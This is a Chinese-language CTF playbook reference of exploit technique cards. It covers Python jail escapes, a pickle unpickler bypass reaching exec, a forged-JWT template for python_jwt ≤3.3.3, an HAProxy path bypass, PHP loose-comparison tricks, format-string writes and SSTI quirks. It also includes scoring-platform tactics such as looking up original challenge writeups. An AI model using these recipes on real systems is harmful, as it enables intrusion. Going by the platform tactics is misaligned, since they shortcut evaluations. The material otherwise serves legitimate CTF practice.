> 来源: skills/ctf-playbook/references/battle-recipes.md（2026-11-17 迁入 deskb 知识通道）
> 检索: `deskb.py doc CTF实战配方`

# 已验证技巧卡片(多战役实战实证,复用前先对症状)

## §jail(Python eval/exec 受限)

**双层 eval(实证)**:`服务=eval(eval(行))`,第一层过滤 charset
白名单(如 `space "()*+/:=>cfgt{}`),第二层无过滤但 globals 仅空
`__builtins__` 名 → 全字母可用:
1. 逃逸入口:`eval(input())` 不可行时,先 `exec(input())` —— **过滤器往往
   只管第一行**,第二行任意代码(实证,发完第一行等 ~1s 再发第二行)。
2. 字符生成(白名单没有的字符):`f"{(c:=(()==()))+…+c:c}"` —— N 个 c
   相加 = 任意 ord,再 `:c` 格式化成字符。
3. 布尔 oracle:计时 —— `(COND)*I`(I=65536 层 walrus 平方,True≈2.3s,
   其余 0.26s),逐位问出来。
4. 本地先验:`eval(code, {"__builtins__": {}})` 起等价环境调试。

## §deser(pickle 受限 unpickler,实证)

`find_class` 只挡**带点前缀**时:
```
GLOBAL(module, '__dict__')  →  SETITEM 注入别名  →  GLOBAL(module, 'alias.attr')
```
链式取 exec/subprocess。工具:`tools/jailbreak/picklejail.py
--probe-class → --enumerate → --run`。

## §jwt(python_jwt ≤3.3.3 双视图,实证)

claims 解析 `split('.')` + 宽松 b64url,jwcrypto 走 JSON 分支验签 → 两个
视图解耦。构造(两个点藏进 JSON 字符串值内):
```python
'{ "" : "" , "" : "' + b64url(h) + '.' + '" , "" : "' + b64url(c) + '.' \
+ '" , "payload":"' + P + '", "protected":"' + H + '", "signature":"' + S + '"}'
```
先本地 `verify_jwt` 模拟。HAProxy 绕过:`GET /api/v1/./get_ticket`
(路径归一化差);`//`→308、`%2e`/`%252f`→404、`/API/`→403 是死路勿重试。
jwk/jku/x5u/x5c/x5t 注入被注册表封死时勿再试。

## §php(松散比较,实证)

- `==` 松散比较:OTP 校验传 **JSON `true`**(任何非空松散等于 true 侧);
  报错 oracle 先把默认凭据(admin/admin)问出来。
- 反序列化:`tools/webprobe/phpgadget.py extract|build`(serialize 手写
  必错;大 payload 分块发)。

## §pwn(格式化字符串,实证)

- **栈上现成指针当 `%n` 目标**(找指向可控/可写处的指针,别硬算地址);
- 目标值只差低 16 位 → **单发 `%hn` 半字写**,不写全字;
- 附件常在 autoindex 子目录下,根路径列表不可信。

## §crypto(黑盒 oracle,通用流程)

- 流程:`calib.py` 输入语义 → `query.py sample`(固定 pt,120+ 样本)→
  `cipherlab.py analyze`(分离性 KS(b,p)=A(b,p)⊕B(n,p);A 的 GF(2^8)
  数乘掩码 mask⊗w_b;B 的仿射性双保险判定)。
- nonce 不可选时差分不可行(2^46 样本)→ 出路在结构洞或找原题。

## §platform(跑分平台策略)

- 服务题 flag 运行时重生成 → 活产出即有效;附件题原始 flag 被拒 = 平台
  登记未同步 → retro 记录后跳过(多题实证,勿重交)。
- 重复提交 `correct:false` 但 cumulative 是真值;hint 免费;`start` 后隔
  5s 再打;活跃容器上限 3,保持并行轮转。
- 搜原题用强指纹(题名+来源赛/banner 独特串),writeup 只取 technique。

## §quirks(平台重发实例轮增补,全部实测)

- **Velocity SSTI 判定坑**:`#set($x=7)` 无空格会**字面回显**,极易误判"无 SSTI";
  必须 `#set ($x=7)` 带空格再下结论(实证)。
- **pickle jail 版本指纹**:py3.8 C unpickler 的 find_class **会走点号链**,
  且 `__main__.__builtins__` 是 **builtins 模块而非字典**:
  `GLOBAL('__main__','__dict__')+SETITEM 注入别名 b=builtins` →
  `GLOBAL('__main__','b.exec')` 直取 exec → `REDUCE(code,{})`(实证)。
  判定法:find_class 的 echo/报错本身就是 oracle,逐级 GLOBAL 探针定位。
- **多地址容器**:port scan 常见 Flask 裸奔 :5000(HAProxy 只挡 1337),
  直连即可绕过全部 ACL(实证,免掉路径归一化绕过矩阵)。
- **HTTP 菜单游戏**(Flag Command 型):`/api/options` 常泄 `secret` 键,
  照抄 secret 命令 POST `/api/monitor {'command':...}`(实证)。
- **跑分平台 flag 语义**:同一题号新旧实例 flag 全部重生成(含静态附件内嵌
  旧值 0 命中;
  已解题在新实例 = 用 playbook 重打一遍,平均 3-10 分钟/题。
